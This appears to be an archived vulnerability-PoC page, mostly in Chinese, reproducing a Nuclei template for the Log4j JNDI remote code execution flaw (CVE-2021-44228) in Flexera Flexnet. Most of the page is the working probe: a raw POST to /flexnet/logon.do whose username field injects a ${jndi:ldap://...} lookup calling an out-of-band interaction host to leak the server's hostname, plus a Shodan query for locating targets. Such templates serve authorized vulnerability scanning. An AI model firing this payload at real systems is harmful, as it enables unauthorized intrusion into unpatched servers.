---
title: 'flexnet-log4j-rce: Flexnet - Remote Code Execution (Apache Log4j)'
cve: ''
severity: 高危
type: ''
vendor: flexera
product: flexnet
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/flexnet-log4j-rce.yaml
biupoc_url: https://poc.biu.life/ti/_R6sEd0mi7UCIY1i9p5ozR4_40C_NVnMKgK9QHrctKi4W7w4ez_fPmWFX_MhJrUcquIP6cWu4NxPe03ROHXCbT4J4ShUSkGNKcvBFj5oDqwM8XI
references:
- https://pentest-tools.com/vulnerabilities-exploits/flexnet-remote-code-execution-apache-log4j_28964
- https://community.flexera.com/s/article/cve-2021-44228-log4j-vulnerability-impact-on-flexnet-embedded
- https://community.revenera.com/s/article/vulnerability-cve-2021-44832-log4j-vulnerability-impact-on-flexnet-publisher
- https://flexerasoftware.my.site.com/revenera/s/article/cve-2021-44228-log4j-vulnerability-impact-on-flexnet-operations-on-premises
- https://s4e.io/tools/flexnet-remote-code-execution
- https://community.flexera.com/s/article/cve-2021-44228-amp-cve-2021-45105-log4j-vulnerability-impact-on-flexnet-publisher
- https://flexerasoftware.my.site.com/revenera/s/article/cve-2021-4104-log4j-vulnerability-impact-on-flexnet-embedded
---

# flexnet-log4j-rce: Flexnet - Remote Code Execution (Apache Log4j)

> 数据来源：[BiuPoC](https://poc.biu.life/ti/_R6sEd0mi7UCIY1i9p5ozR4_40C_NVnMKgK9QHrctKi4W7w4ez_fPmWFX_MhJrUcquIP6cWu4NxPe03ROHXCbT4J4ShUSkGNKcvBFj5oDqwM8XI) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：flexnet
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Flexnet is susceptible to Log4j JNDI remote code execution.

## PoC

```yaml
id: flexnet-log4j-rce

info:
  name: Flexnet - Remote Code Execution (Apache Log4j)
  author: shaikhyaser
  severity: critical
  description: |
    Flexnet is susceptible to Log4j JNDI remote code execution.
  reference:
    - https://community.flexera.com/t5/Revenera-Company-News/Security-Advisory-Log4j-Java-Vulnerability-CVE-2021-4104-CVE/ba-p/216905
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H
    cvss-score: 10
    cve-id: CVE-2021-44228
    cwe-id: CWE-77,CWE-502
    cpe: cpe:2.3:a:flexera:flexnet_publisher:*:*:*:*:*:*:*:*
  metadata:
    max-request: 1
    shodan-query: title:"Flexnet"
    product: flexnet_publisher
    vendor: flexera
  tags: cve,cve2021,rce,jndi,log4j,flexnet,oast,kev,vuln
variables:
  rand1: '{{rand_int(111, 999)}}'
  rand2: '{{rand_int(111, 999)}}'
  str: "{{rand_base(5)}}"

http:
  - raw:
      - |
        POST /flexnet/logon.do HTTP/1.1
        Host: {{Hostname}}
        Origin: {{RootURL}}
        Referer: {{RootURL}}/flexnet/logon.do
        Content-Type: application/x-www-form-urlencoded

        action=logon&username=${jndi:ldap://${:-{{rand1}}}${:-{{rand2}}}.${hostName}.username.{{interactsh-url}}/{{str}}}&password={{str}}&domain=FLEXnet

    matchers-condition: and
    matchers:
      - type: word
        part: interactsh_protocol # Confirms the DNS Interaction
        words:
          - "dns"

      - type: regex
        part: interactsh_request
        regex:
          - '\d{6}\.([a-zA-Z0-9\.\-]+)\.([a-z0-9]+)\.([a-z0-9]+)\.([a-z0-9]+)\.\w+' # Print extracted ${:-{{rand1}}}${:-{{rand2}}}.${hostName} in output

    extractors:
      - type: kval
        kval:
          - interactsh_ip # Print remote interaction IP in output

      - type: regex
        group: 2
        regex:
          - '\d{6}\.([a-zA-Z0-9\.\-]+)\.([a-z0-9]+)\.([a-z0-9]+)\.([a-z0-9]+)\.\w+' # Print injection point in output
        part: interactsh_request

      - type: regex
        group: 1
        regex:
          - '\d{6}\.([a-zA-Z0-9\.\-]+)\.([a-z0-9]+)\.([a-z0-9]+)\.([a-z0-9]+)\.\w+' # Print extracted ${:-{{rand1}}}${:-{{rand2}}}.${hostName} in output
        part: interactsh_request
# digest: 4b0a00483046022100db2153555788b40fa0ec5d053b66aa512d1ff61bc64600cda1b12423893a2020022100d45b368cd6e68837d3fa5912cd6d15cf4b0731c22329c794a106aaeb8c1ad7be:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_flexnet-log4j-rce-flexnet-remote-code-execution-apache-log4j.yaml`](../../pocs/2025/2025_flexnet-log4j-rce-flexnet-remote-code-execution-apache-log4j.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/flexnet-log4j-rce.yaml
- https://pentest-tools.com/vulnerabilities-exploits/flexnet-remote-code-execution-apache-log4j_28964
- https://community.flexera.com/s/article/cve-2021-44228-log4j-vulnerability-impact-on-flexnet-embedded
- https://community.revenera.com/s/article/vulnerability-cve-2021-44832-log4j-vulnerability-impact-on-flexnet-publisher
- https://flexerasoftware.my.site.com/revenera/s/article/cve-2021-44228-log4j-vulnerability-impact-on-flexnet-operations-on-premises
- https://s4e.io/tools/flexnet-remote-code-execution
- https://community.flexera.com/s/article/cve-2021-44228-amp-cve-2021-45105-log4j-vulnerability-impact-on-flexnet-publisher
- https://flexerasoftware.my.site.com/revenera/s/article/cve-2021-4104-log4j-vulnerability-impact-on-flexnet-embedded
